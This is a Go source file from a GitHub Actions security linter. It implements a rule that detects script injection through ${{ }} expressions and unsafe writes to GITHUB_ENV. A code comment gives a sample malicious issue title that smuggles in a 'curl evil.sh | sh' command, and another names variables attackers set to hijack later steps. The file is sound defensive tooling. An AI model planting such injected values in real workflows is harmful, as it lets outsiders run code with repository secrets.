package rules

import (
	"fmt"
	"regexp"
	"strings"

	"github.com/an2743055-coder/kensa/internal/expr"
	"github.com/an2743055-coder/kensa/internal/workflow"
)

// ScriptInjection (K3) finds untrusted values pasted into a script.
//
// GitHub replaces `${{ ... }}` with its value *before* the shell (or the
// JavaScript of actions/github-script) runs. An issue titled
// `x"; curl evil.sh | sh; echo "` becomes part of the program. The fix is
// to pass the value through an environment variable, which the shell reads
// as data: env: TITLE: ${{ github.event.issue.title }}, then "$TITLE".
type ScriptInjection struct{}

func (ScriptInjection) Meta() Meta {
	return Meta{
		ID:      "K3",
		Name:    "script-injection",
		Default: High,
		Summary: "Untrusted input is pasted into a script with ${{ }}",
		Description: "Issue titles, PR bodies, branch names and commit messages are set by outsiders. " +
			"Written into run: or github-script with ${{ }}, they become code. Pass them through env: instead.",
	}
}

func (r ScriptInjection) Check(w *workflow.Workflow) []Finding {
	var out []Finding
	for _, j := range w.Jobs {
		for _, s := range j.Steps {
			if s.Run != nil {
				out = append(out, r.scan(w, j, s, *s.Run, "run")...)
				out = append(out, r.envFile(w, j, s)...)
			}
			if s.Uses != nil && isGithubScript(s.Uses.Str) {
				if v, ok := s.With["script"]; ok {
					out = append(out, r.scan(w, j, s, v, "script")...)
				}
			}
		}
	}
	return out
}

func (r ScriptInjection) scan(w *workflow.Workflow, j *workflow.Job, s *workflow.Step, v workflow.Value, where string) []Finding {
	var out []Finding
	seen := map[string]bool{} // one finding per line and value, even if it is used twice there
	for _, e := range expr.Find(v.Str) {
		t, ok := tainted(w, e.Body)
		if ok {
			t.events = ungated(w, j, s, t.events)
			ok = len(t.events) > 0
		}
		if !ok {
			continue
		}
		text := v.Str[e.Start:e.End]
		at := w.Locate(v, e.Start, text)
		if k := fmt.Sprint(at.Line, t.ref); seen[k] {
			continue
		} else {
			seen[k] = true
		}
		sev, why := Medium, "fork pull requests get a read-only token and no secrets, so the damage is limited"
		if anyPrivileged(t.events) {
			sev, why = High, "this trigger runs with the repository's secrets and a token that can write"
		} else if len(t.events) == 1 && t.events[0] == "push" {
			why = "only people who can push (or whose commits get merged) control this value"
		}
		name := envName(t.input)
		out = append(out, finding(r.Meta(), sev, w.Path, at,
			fmt.Sprintf("%s in step %q reads %s, which outsiders control (trigger: %s); %s",
				where, s.Label(), t.ref, strings.Join(t.events, ", "), why),
			fmt.Sprintf("Add `%s: %s` under the step's env: and use \"$%s\" in the script instead.", name, text, name)))
	}
	return out
}

var (
	shellVar = regexp.MustCompile(`\$\{?([A-Za-z_][A-Za-z0-9_]*)\}?`)
	// randomDelimiter is the documented safe way to write a multi-line
	// value: NAME<<$DELIMITER, with a delimiter an outsider cannot guess.
	randomDelimiter = regexp.MustCompile(`<<\s*"?\$\{?[A-Za-z_]`)
)

// envFile finds untrusted text written to GITHUB_ENV through a step's
// env: variable, such as echo "BODY=$BODY" >> "$GITHUB_ENV".
//
// Reading the value through env: keeps it out of this script, but GITHUB_ENV
// takes one NAME=value per line. A body or commit message can hold line
// breaks, so its second line can set any variable for the later steps
// (BASH_ENV, NODE_OPTIONS, LD_PRELOAD), which then run the outsider's code.
// Titles and branch names cannot hold line breaks and are not reported.
func (r ScriptInjection) envFile(w *workflow.Workflow, j *workflow.Job, s *workflow.Step) []Finding {
	script := s.Run.Str
	if !strings.Contains(script, "GITHUB_ENV") || randomDelimiter.MatchString(script) {
		return nil
	}
	var out []Finding
	offset := 0
	for _, line := range strings.SplitAfter(script, "\n") {
		start := offset
		offset += len(line)
		if !strings.Contains(line, "GITHUB_ENV") {
			continue
		}
		for _, m := range shellVar.FindAllStringSubmatchIndex(line, -1) {
			name := line[m[2]:m[3]]
			v, ok := s.Env[name]
			if !ok {
				continue
			}
			t, ok := taintedMultiline(w, v.Str)
			if ok {
				t.events = ungated(w, j, s, t.events)
				ok = len(t.events) > 0
			}
			if !ok {
				continue
			}
			sev := Medium
			if anyPrivileged(t.events) {
				sev = High
			}
			text := line[m[0]:m[1]]
			out = append(out, finding(r.Meta(), sev, w.Path, w.Locate(*s.Run, start+m[0], text),
				fmt.Sprintf("run in step %q writes %s, which holds %s, to GITHUB_ENV (trigger: %s); a line break in it lets outsiders set any variable for later steps",
					s.Label(), text, t.ref, strings.Join(t.events, ", ")),
				"Do not put untrusted text in GITHUB_ENV. Give it to each later step that needs it with env:, or use a random delimiter (NAME<<$DELIMITER)."))
			break // one finding per line
		}
	}
	return out
}

// taintedMultiline is tainted, limited to values that can hold a line break.
func taintedMultiline(w *workflow.Workflow, value string) (taint, bool) {
	for _, e := range expr.Find(value) {
		if t, ok := tainted(w, e.Body); ok && (strings.HasSuffix(t.input, ".body") || strings.HasSuffix(t.input, ".message")) {
			return t, true
		}
	}
	return taint{}, false
}

func isGithubScript(uses string) bool {
	return strings.HasPrefix(strings.ToLower(uses), "actions/github-script@")
}

// envName suggests an environment variable name for an input path:
// github.event.issue.title -> ISSUE_TITLE.
func envName(path string) string {
	parts := strings.Split(path, ".")
	var keep []string
	for i := len(parts) - 1; i >= 0 && len(keep) < 2; i-- {
		if p := parts[i]; p != "*" && p != "event" && p != "github" {
			keep = append([]string{p}, keep...)
		}
	}
	return strings.ToUpper(strings.ReplaceAll(strings.Join(keep, "_"), "-", "_"))
}

// ungated drops the events for which the step is gated to this repository's
// own branches (a pull request from a branch of it, a workflow_run fired by
// its own pushes): there the text comes from people who can already push.
// Merged pull requests do not count: their titles are still an outsider's.
func ungated(w *workflow.Workflow, j *workflow.Job, s *workflow.Step, events []string) []string {
	var keep []string
	for _, e := range events {
		if !gatedFor(w, j, s, e, false) {
			keep = append(keep, e)
		}
	}
	return keep
}
